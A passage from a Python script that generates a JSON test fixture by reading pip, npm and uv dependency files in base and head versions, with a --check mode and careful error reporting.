    tools = tool_versions()
    from pip._internal.utils.filetypes import ARCHIVE_EXTENSIONS
    if set(ARCHIVE_EXTENSIONS) != set(PIP_ARCHIVE_EXTENSIONS):
        raise ToolMissing(f"pip {tools['pip']} lists archive extensions {sorted(ARCHIVE_EXTENSIONS)}: update PIP_ARCHIVE_EXTENSIONS")
    cases = {}
    npm_jobs = []
    for c in CASES:
        if c["tool"] == "npm":
            kind = "lock" if c["name"] == "package-lock.json" else "manifest"
            npm_jobs += [{"kind": kind, "text": c["base"]}, {"kind": kind, "text": c["head"]}]
    npm_out = iter(read_npm(npm_jobs))
    for c in CASES:
        if c["tool"] == "pip":
            readings = (read_pip(c["base"]), read_pip(c["head"]))
        elif c["tool"] == "npm":
            readings = (next(npm_out), next(npm_out))
        else:
            readings = (read_uv(c["base"], c["pyproject"]), read_uv(c["head"], c["pyproject"]))
        cases[c["id"]] = {**c, "base_reading": readings[0], "head_reading": readings[1]}
    return {"generated_by": "scripts/gen_reading_fixture.py", "tools": tools, "cases": cases}


def run_main(argv: list[str]) -> int:
    if set(argv) - {"--check"}:
        print(__doc__)
        return 2
    try:
        built = build()
    except ToolMissing as error:
        print(f"gen_reading_fixture: cannot run: {' '.join(str(error).split())}", file=sys.stderr)  # one line: node prints a stack
        return 2
    text = json.dumps(built, indent=1, sort_keys=True, ensure_ascii=True) + "\n"
    if "--check" in argv:
        same = FIXTURE.is_file() and FIXTURE.read_text(encoding="utf-8") == text
        print("fixture is current" if same else f"fixture differs from the tools' readings: rerun without --check to refresh {FIXTURE}")
        return 0 if same else 1
    FIXTURE.write_text(text, encoding="utf-8", newline="\n")
    print(f"wrote {FIXTURE.relative_to(ROOT)}: {len(built['cases'])} cases, tools {built['tools']}")
    return 0


def main(argv: list[str]) -> int:
    try:
        if sys.stderr is None:  # print(file=None) would write the messages to stdout
            sys.stderr = open(os.devnull, "w", encoding="utf-8")
        for stream in (sys.stdout, sys.stderr):
            if hasattr(stream, "reconfigure"):  # not None, and not a test's StringIO
                stream.reconfigure(encoding="utf-8", errors="backslashreplace")
        return run_main(argv)
    except Exception as error:  # 1 means the fixture differs; anything unexpected is "could not run"
        print(f"gen_reading_fixture: internal error: {type(error).__name__}: {' '.join(str(error).split())}", file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
